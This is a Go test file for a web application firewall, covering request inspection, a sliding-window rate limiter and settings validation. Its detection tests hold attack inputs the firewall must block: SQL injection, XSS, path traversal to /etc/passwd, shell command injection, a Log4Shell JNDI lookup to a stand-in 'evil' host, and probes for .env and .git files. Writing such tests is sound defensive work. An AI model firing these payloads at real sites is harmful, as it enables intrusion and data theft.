package waf

import (
	"io"
	"net/http/httptest"
	"net/netip"
	"strings"
	"testing"
	"time"
)

func mustPolicy(t *testing.T, mut func(*Settings)) *Policy {
	t.Helper()
	s := DefaultSettings()
	if mut != nil {
		mut(&s)
	}
	p, err := Compile(1, s)
	if err != nil {
		t.Fatalf("Compile: %v", err)
	}
	return p
}

func TestInspect(t *testing.T) {
	client := netip.MustParseAddr("203.0.113.7")
	tests := []struct {
		name     string
		mut      func(*Settings)
		method   string
		target   string
		body     string
		ctype    string
		ua       string
		ip       netip.Addr
		wantRule string
	}{
		{name: "benign page", target: "/products?id=42&q=sleep+well"},
		{name: "benign persian search", target: "/search?q=%D8%B3%D9%84%D8%A7%D9%85"},
		{name: "sqli union select", target: "/item?id=1%20UNION%20SELECT%20password%20FROM%20users", wantRule: RuleSQLi},
		{name: "sqli or 1=1", target: "/login?u=admin'%20or%201=1--", wantRule: RuleSQLi},
		{name: "sqli double encoded", target: "/x?id=1%2520union%2520select%25201", wantRule: RuleSQLi},
		{name: "sqli comment obfuscation", target: "/x?id=1/**/union/**/select/**/1", wantRule: RuleSQLi},
		{name: "xss script tag", target: "/s?q=%3Cscript%3Ealert(1)%3C/script%3E", wantRule: RuleXSS},
		{name: "xss in json body", method: "POST", target: "/api/comment",
			body: `{"text":"<img src=x onerror=alert(1)>"}`, ctype: "application/json", wantRule: RuleXSS},
		{name: "multipart body not scanned", method: "POST", target: "/upload",
			body: "<script>", ctype: "multipart/form-data; boundary=x"},
		{name: "path traversal", target: "/download?file=../../etc/passwd", wantRule: RulePathTraversal},
		{name: "encoded traversal", target: "/static/%2e%2e%2f%2e%2e%2fsecret", wantRule: RulePathTraversal},
		{name: "command injection", target: "/ping?host=1.1.1.1;cat%20index.php", wantRule: RuleCommandInjection},
		{name: "command injection subshell", target: "/ping?host=$(whoami)", wantRule: RuleCommandInjection},
		{name: "log4shell", target: "/?x=${jndi:ldap://evil/a}", wantRule: RuleCommandInjection},
		{name: "env file", target: "/.env", wantRule: RuleSensitiveFile},
		{name: "env variant", target: "/app/.env.production", wantRule: RuleSensitiveFile},
		{name: "git dir", target: "/.git/config", wantRule: RuleSensitiveFile},
		{name: "sql dump", target: "/backup/site.sql", wantRule: RuleSensitiveFile},
		{name: "scanner ua", target: "/", ua: "sqlmap/1.7", wantRule: RuleBadBot},
		{name: "normal ua", target: "/", ua: "Mozilla/5.0 (Windows NT 10.0)"},
		{name: "rule disabled", target: "/.env", mut: func(s *Settings) { s.BlockSensitiveFiles = false }},
		{name: "blocklisted ip", target: "/", wantRule: RuleIPBlocklist,
			mut: func(s *Settings) { s.IPBlocklist = []string{"203.0.113.0/24"} }},
		{name: "allowlist bypasses rules", target: "/.env",
			mut: func(s *Settings) { s.IPAllowlist = []string{"203.0.113.7"} }},
		{name: "protected path blocked", target: "/wp-admin/options.php", wantRule: RuleProtectedPath,
			mut: func(s *Settings) { s.ProtectedPaths.Enabled = true }},
		{name: "protected path case-insensitive", target: "/ADMIN", wantRule: RuleProtectedPath,
			mut: func(s *Settings) { s.ProtectedPaths.Enabled = true }},
		{name: "protected path prefix is not a match", target: "/administrator-guide",
			mut: func(s *Settings) { s.ProtectedPaths.Enabled = true }},
		{name: "protected path allowed ip", target: "/admin",
			mut: func(s *Settings) {
				s.ProtectedPaths.Enabled = true
				s.ProtectedPaths.AllowedIPs = []string{"203.0.113.7"}
			}},
		{name: "body too large", method: "POST", target: "/upload", body: strings.Repeat("a", 2048),
			ctype: "application/octet-stream", wantRule: RuleBodyTooLarge,
			mut: func(s *Settings) { s.MaxBodyKB = 1 }},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			p := mustPolicy(t, tt.mut)
			method := tt.method
			if method == "" {
				method = "GET"
			}
			var body io.Reader
			if tt.body != "" {
				body = strings.NewReader(tt.body)
			}
			r := httptest.NewRequest(method, tt.target, body)
			if tt.ctype != "" {
				r.Header.Set("Content-Type", tt.ctype)
			}
			if tt.ua != "" {
				r.Header.Set("User-Agent", tt.ua)
			}
			ip := tt.ip
			if !ip.IsValid() {
				ip = client
			}
			v := p.Inspect(r, ip, NewRateLimiter())
			if v.Rule != tt.wantRule {
				t.Fatalf("rule = %q (detail %q), want %q", v.Rule, v.Detail, tt.wantRule)
			}
		})
	}
}

func TestInspectKeepsBodyIntact(t *testing.T) {
	p := mustPolicy(t, nil)
	body := strings.Repeat("x", bodyInspectLimit+1234)
	r := httptest.NewRequest("POST", "/form", strings.NewReader(body))
	r.Header.Set("Content-Type", "text/plain")
	if v := p.Inspect(r, netip.MustParseAddr("198.51.100.1"), nil); v.Matched() {
		t.Fatalf("unexpected match %+v", v)
	}
	got, err := io.ReadAll(r.Body)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != body {
		t.Fatalf("body changed: got %d bytes, want %d", len(got), len(body))
	}
}

func TestRateLimiter(t *testing.T) {
	now := time.Date(2026, 1, 1, 12, 0, 0, 0, time.UTC)
	rl := NewRateLimiter()
	rl.now = func() time.Time { return now }
	ip := netip.MustParseAddr("192.0.2.1")

	for i := range 10 {
		if !rl.Allow(1, ip, 10) {
			t.Fatalf("request %d blocked, want allowed", i)
		}
	}
	if rl.Allow(1, ip, 10) {
		t.Fatal("11th request allowed, want blocked")
	}
	if !rl.Allow(2, ip, 10) {
		t.Fatal("other site shares the same counter")
	}
	if !rl.Allow(1, netip.MustParseAddr("192.0.2.2"), 10) {
		t.Fatal("other IP shares the same counter")
	}

	// Half-way through the next minute about half the previous count remains.
	now = now.Add(90 * time.Second)
	allowed := 0
	for range 10 {
		if rl.Allow(1, ip, 10) {
			allowed++
		}
	}
	if allowed != 5 {
		t.Fatalf("allowed %d in sliding window, want 5", allowed)
	}

	// IPv6 addresses in one /64 share a bucket.
	a := netip.MustParseAddr("2001:db8::1")
	b := netip.MustParseAddr("2001:db8::ffff")
	for range 3 {
		rl.Allow(3, a, 3)
	}
	if rl.Allow(3, b, 3) {
		t.Fatal("IPv6 /64 neighbour not limited")
	}

	now = now.Add(5 * time.Minute)
	rl.sweep()
	if n := len(rl.entries); n != 0 {
		t.Fatalf("%d stale entries after sweep", n)
	}
}

func TestValidate(t *testing.T) {
	bad := []func(*Settings){
		func(s *Settings) { s.Mode = "panic" },
		func(s *Settings) { s.IPBlocklist = []string{"999.1.1.1"} },
		func(s *Settings) { s.IPAllowlist = []string{"10.0.0.0/99"} },
		func(s *Settings) { s.ProtectedPaths.Paths = []string{"admin"} },
		func(s *Settings) { s.RateLimit.RequestsPerMinute = 1 },
		func(s *Settings) { s.MaxBodyKB = -5 },
	}
	for i, mut := range bad {
		s := DefaultSettings()
		mut(&s)
		s.Normalize()
		if err := s.Validate(); err == nil {
			t.Errorf("case %d: Validate() = nil, want error", i)
		}
	}
}
